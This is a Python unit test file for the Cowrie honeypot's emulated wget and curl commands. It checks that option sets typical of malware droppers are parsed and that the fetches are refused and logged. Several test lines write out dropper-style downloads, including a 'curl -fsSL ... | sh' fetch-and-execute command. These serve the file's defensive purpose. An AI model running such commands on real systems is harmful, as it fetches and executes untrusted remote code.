# SPDX-FileCopyrightText: 2026 Steve Freegard
#
# SPDX-License-Identifier: BSD-3-Clause

# ABOUTME: Tests wget and curl command lines as droppers and install scripts
# ABOUTME: write them: real options are accepted, the URL is fetched or reported.

from __future__ import annotations

import getopt
import os
import shlex
import tempfile
import unittest
from typing import Any
from unittest.mock import patch

from cowrie.commands import curl as curl_module
from cowrie.commands import wget as wget_module
from cowrie.core import download_options
from cowrie.core.download import NOT_ALLOWED, ONLY_FIRST_URL
from cowrie.shell.protocol import HoneyPotInteractiveProtocol
from cowrie.test.eventcapture import capture_events
from cowrie.test.fake_server import FakeAvatar, FakeServer
from cowrie.test.fake_transport import FakeTransport

os.environ["COWRIE_HONEYPOT_DATA_PATH"] = "data"
os.environ["COWRIE_HONEYPOT_DOWNLOAD_PATH"] = tempfile.gettempdir()
os.environ["COWRIE_SHELL_FILESYSTEM"] = "src/cowrie/data/fs.pickle"

PROMPT = b"root@unitTest:~# "
U = "http://203.0.113.9/x.sh"
V = "http://203.0.113.10/y.sh"

# What the emulated commands' own parsers accept (commands/wget.py, curl.py):
# everything parse() hands on must be within this.
EMULATED = {
    "wget": (
        "hcqO:TP:",
        [
            "help",
            "quiet",
            "header=",
            "max-redirect=",
            "post-data",
            "timeout=",
            "tries=",
        ],
    ),
    "curl": ("Lsho:IO", ["help", "manual", "silent", "head"]),
}


class ParseTests(unittest.TestCase):
    maxDiff = None

    def parse(self, line: str) -> download_options.Parsed:
        tool, *args = shlex.split(line)
        parsed = download_options.parse(tool, args)
        short, long = EMULATED[tool]
        _, rest = getopt.getopt(parsed.args, short, long)
        self.assertLessEqual(len(rest), 1, f"{line}: more than a URL is left: {rest}")
        return parsed

    def check(self, line: str, args: list[str], more: list[str] | None = None) -> None:
        parsed = self.parse(line)
        self.assertEqual(parsed.args, args, line)
        self.assertEqual(parsed.more_urls, more or [], line)

    def error(self, line: str) -> str:
        tool, *args = shlex.split(line)
        with self.assertRaises(download_options.OptionError) as caught:
            download_options.parse(tool, args)
        return download_options.message(tool, caught.exception)


class WgetParseTests(ParseTests):
    def test_options_the_emulation_does_not_implement_are_dropped(self) -> None:
        for line, args in (
            (f"wget -nc {U} -O ./dropper", ["-O", "./dropper", U]),
            (f"wget --no-check-certificate {U}", [U]),
            (f"wget -t 3 -T 10 {U}", [U]),
            (f"wget -t3 -T10 {U}", [U]),
            (f"wget -4 {U}", [U]),
            (f"wget -U Mozilla/5.0 {U}", [U]),
            (f"wget --user-agent='Mozilla/5.0 (X11)' {U}", [U]),
            (f"wget --user-agent 'Mozilla/5.0 (X11)' {U}", [U]),
            (f"wget -N --tries=2 {U}", [U]),
            (f"wget --header 'X-A: b' --timeout=5 --no-cache {U}", [U]),
            (f"wget -e use_proxy=no {U}", [U]),
            (f"wget --post-data 'a=b' {U}", [U]),
        ):
            with self.subTest(line=line):
                self.check(line, args)

    def test_options_the_emulation_implements_are_passed_on(self) -> None:
        for line, args in (
            (f"wget {U}", [U]),
            (f"wget -q {U}", ["-q", U]),
            (f"wget -qO- {U}", ["-q", "-O", "-", U]),
            (f"wget -q -O - {U}", ["-q", "-O", "-", U]),
            (f"wget -O /tmp/f {U}", ["-O", "/tmp/f", U]),
            (f"wget {U} -O /tmp/f", ["-O", "/tmp/f", U]),
            (f"wget --output-document=/tmp/f --quiet {U}", ["-q", "-O", "/tmp/f", U]),
            (f"wget -c -P /tmp {U}", ["-c", "-P", "/tmp", U]),
            (f"wget --directory-prefix /var/tmp {U}", ["-P", "/var/tmp", U]),
            ("wget 203.0.113.9/x.sh", ["203.0.113.9/x.sh"]),
            ("wget", []),
            ("wget --help", ["--help"]),
        ):
            with self.subTest(line=line):
                self.check(line, args)

    def test_options_that_silence_the_terminal(self) -> None:
        for line, args in (
            (f"wget -nv {U}", ["-q", U]),
            # -o names the log file, not the download
            (f"wget -o /dev/null {U}", ["-q", U]),
            (f"wget -a log {U}", ["-q", U]),
            (f"wget --spider {U}", ["-O", "/dev/null", U]),
        ):
            with self.subTest(line=line):
                self.check(line, args)

    def test_background(self) -> None:
        self.assertEqual(
            self.parse(f"wget -b {U}").notice,
            "Continuing in background, pid {pid}.\n"
            "Output will be written to 'wget-log'.\n",
        )
        self.assertEqual(
            self.parse(f"wget -bq {U}").notice,
            "Continuing in background, pid {pid}.\n",
        )
        self.assertIsNone(self.parse(f"wget -q {U}").notice)

    def test_further_urls_are_returned(self) -> None:
        self.check(f"wget -q {U} {V}", ["-q", U], [V])
        self.check(
            f"wget {U} --no-check-certificate {V} -P /tmp", ["-P", "/tmp", U], [V]
        )
        self.check(f"wget -- {U} {V}", [U], [V])

    def test_long_options_may_be_shortened(self) -> None:
        self.check(f"wget --no-check-cert --tri 2 --quiet {U}", ["-q", U])
        self.check(f"wget --output-doc=f {U}", ["-O", "f", U])

    def test_options_wget_does_not_have(self) -> None:
        # The wording of GNU Wget 1.21.
        usage = (
            "Usage: wget [OPTION]... [URL]...\n\nTry `wget --help' for more options.\n"
        )
        self.assertEqual(
            self.error(f"wget --bogus {U}"),
            "wget: unrecognized option '--bogus'\n" + usage,
        )
        self.assertEqual(
            self.error(f"wget -Z {U}"), "wget: invalid option -- 'Z'\n" + usage
        )
        self.error(f"wget --no {U}")  # ambiguous

    def test_wget_option_without_its_argument(self) -> None:
        # The wording of GNU Wget 1.25.
        usage = (
            "Usage: wget [OPTION]... [URL]...\n\nTry `wget --help' for more options.\n"
        )
        for line, first in (
            ("wget -O", "wget: option requires an argument -- 'O'\n"),
            (f"wget {U} -qt", "wget: option requires an argument -- 't'\n"),
            ("wget --tries", "wget: option '--tries' requires an argument\n"),
            (f"wget {U} --tri", "wget: option '--tries' requires an argument\n"),
        ):
            with self.subTest(line=line):
                self.assertEqual(self.error(line), first + usage)


class CurlParseTests(ParseTests):
    def test_options_the_emulation_does_not_implement_are_dropped(self) -> None:
        for line, args in (
            (f"curl -fsSL {U}", ["-s", "-L", U]),
            (f"curl -k -L -f -sS {U} -o x2", ["-s", "-L", "-o", "x2", U]),
            (f"curl --insecure --retry 3 -m 10 {U} -o x3", ["-o", "x3", U]),
            (f"curl --connect-timeout 5 -O {U}", ["-O", U]),
            (f"curl -4 -s {U}", ["-s", U]),
            (f"curl -A Mozilla -H 'X: y' -s {U}", ["-s", U]),
            (f"curl -s --output x5 {U}", ["-s", "-o", "x5", U]),
            (f"curl -x http://203.0.113.5:8080 -s {U} -o x6", ["-s", "-o", "x6", U]),
            (f"curl -X POST -d a=b -s {U} -o x9", ["-s", "-o", "x9", U]),
            (f"curl --silent --location --remote-name {U}", ["-s", "-L", "-O", U]),
            (f"curl -sSLo /tmp/f {U}", ["-s", "-L", "-o", "/tmp/f", U]),
            (f"curl -m10 -o/tmp/f {U}", ["-o", "/tmp/f", U]),
            (f"curl -s --url {U} -o f", ["-s", "-o", "f", U]),
            (f"curl -u user:pw -e http://ref/ -b c=1 {U}", [U]),
        ):
            with self.subTest(line=line):
                self.check(line, args)

    def test_options_the_emulation_implements_are_passed_on(self) -> None:
        for line, args in (
            (f"curl {U}", [U]),
            (f"curl -O {U}", ["-O", U]),
            (f"curl -sO {U}", ["-s", "-O", U]),
            (f"curl -I {U}", ["-I", U]),
            (f"curl -o f {U}", ["-o", "f", U]),
            ("curl", []),
            ("curl --help", ["--help"]),
        ):
            with self.subTest(line=line):
                self.check(line, args)

    def test_each_url_takes_its_own_output(self) -> None:
        """`curl U -o a V -o b`: the first -o belongs to the first URL."""
        self.check(f"curl -s {U} -o a {V} -o b", ["-s", "-o", "a", U], [V])
        self.check(f"curl -O {U} -O {V}", ["-O", U], [V])
        self.check(f"curl --remote-name-all {U} {V}", ["-O", U], [V])

    def test_double_dash_ends_the_options(self) -> None:
        self.check(f"curl -s -- {U}", ["-s", U])
        self.check(f"curl -- {U} {V}", [U], [V])
        self.check("curl --", [])

    def test_options_curl_does_not_have(self) -> None:
        # The wording of curl 7.81.
        more = "curl: try 'curl --help' or 'curl --manual' for more information\n"
        self.assertEqual(
            self.error(f"curl --bogus {U}"), "curl: option --bogus: is unknown\n" + more
        )
        self.assertEqual(
            self.error(f"curl -9 {U}"), "curl: option -9: is unknown\n" + more
        )
        self.assertEqual(
            self.error("curl -o"), "curl: option -o: requires parameter\n" + more
        )
        self.assertEqual(
            self.error(f"curl --output=x {U}"),
            "curl: option --output=x: is unknown\n" + more,
        )


class CommandTests(unittest.TestCase):
    """The commands themselves, on a URL the honeypot refuses to contact: the
    failed-download event shows that the line got as far as its URL."""

    BLOCKED = "http://10.11.12.13/bins/x.sh"

    def setUp(self) -> None:
        self.proto = HoneyPotInteractiveProtocol(FakeAvatar(FakeServer()))
        self.tr = FakeTransport("", "31337")
        self.proto.makeConnection(self.tr)
        self.tr.clear()
        self.events = capture_events(self.proto)
        # The limiters are module state shared by the whole suite: keep the
        # requests other tests made to these hosts from counting here.
        for limiter in (wget_module.wget_rate_limiter, curl_module.curl_rate_limiter):
            patcher = patch.object(limiter, "check", return_value=True)
            patcher.start()
            self.addCleanup(patcher.stop)

    def tearDown(self) -> None:
        self.proto.connectionLost()

    def run_line(self, line: str) -> tuple[bytes, list[tuple[Any, Any]]]:
        del self.events[:]
        self.tr.clear()
        self.proto.lineReceived(line.encode() + b"\n")
        self.assertEqual(len(self.proto.cmdstack), 1, line)
        failed = [
            (e["url"], e["error"])
            for e in self.events
            if e["eventid"] == "cowrie.session.file_download.failed"
        ]
        return self.tr.value(), failed

    def test_real_options_reach_the_url(self) -> None:
        for line in (
            f"wget -nc {self.BLOCKED} -O ./dropper",
            f"wget --no-check-certificate -q {self.BLOCKED}",
            f"wget -t 3 -T 10 -U Mozilla {self.BLOCKED}",
            f"curl -fsSL {self.BLOCKED}",
            f"curl -k --retry 3 -m 10 {self.BLOCKED} -o x",
            f"curl -A Mozilla -H 'X: y' -s --output x {self.BLOCKED}",
            f"curl -fsSL {self.BLOCKED} | sh",
        ):
            with self.subTest(line=line):
                out, failed = self.run_line(line)
                self.assertEqual(failed, [(self.BLOCKED, NOT_ALLOWED)])
                self.assertNotIn(b"option", out)

    def test_further_urls_are_reported_not_fetched(self) -> None:
        second = "http://10.11.12.14/y.sh"
        for line in (
            f"wget -q {self.BLOCKED} {second}",
            f"curl -s {self.BLOCKED} -o a {second} -o b",
        ):
            with self.subTest(line=line):
                _, failed = self.run_line(line)
                self.assertEqual(
                    sorted(failed),
                    [(self.BLOCKED, NOT_ALLOWED), (second, ONLY_FIRST_URL)],
                )

    def test_unknown_option_is_refused_with_status_2(self) -> None:
        for line, first in (
            (f"wget --bogus {self.BLOCKED}", b"wget: unrecognized option '--bogus'\n"),
            (f"curl --bogus {self.BLOCKED}", b"curl: option --bogus: is unknown\n"),
        ):
            with self.subTest(line=line):
                out, failed = self.run_line(line + "; echo status=$?")
                self.assertTrue(out.startswith(first), out)
                self.assertIn(b"status=2\n", out)
                self.assertEqual(failed, [])

    def test_wget_background_notice(self) -> None:
        out, failed = self.run_line(f"wget -b {self.BLOCKED}")
        self.assertRegex(
            out,
            rb"^Continuing in background, pid \d+\.\n"
            rb"Output will be written to 'wget-log'\.\n",
        )
        self.assertEqual(failed, [(self.BLOCKED, NOT_ALLOWED)])

    def test_wget_background_without_url_gives_no_notice(self) -> None:
        out, failed = self.run_line("wget -b")
        self.assertTrue(out.startswith(b"wget: missing URL\n"), out)
        self.assertEqual(failed, [])


if __name__ == "__main__":
    unittest.main()
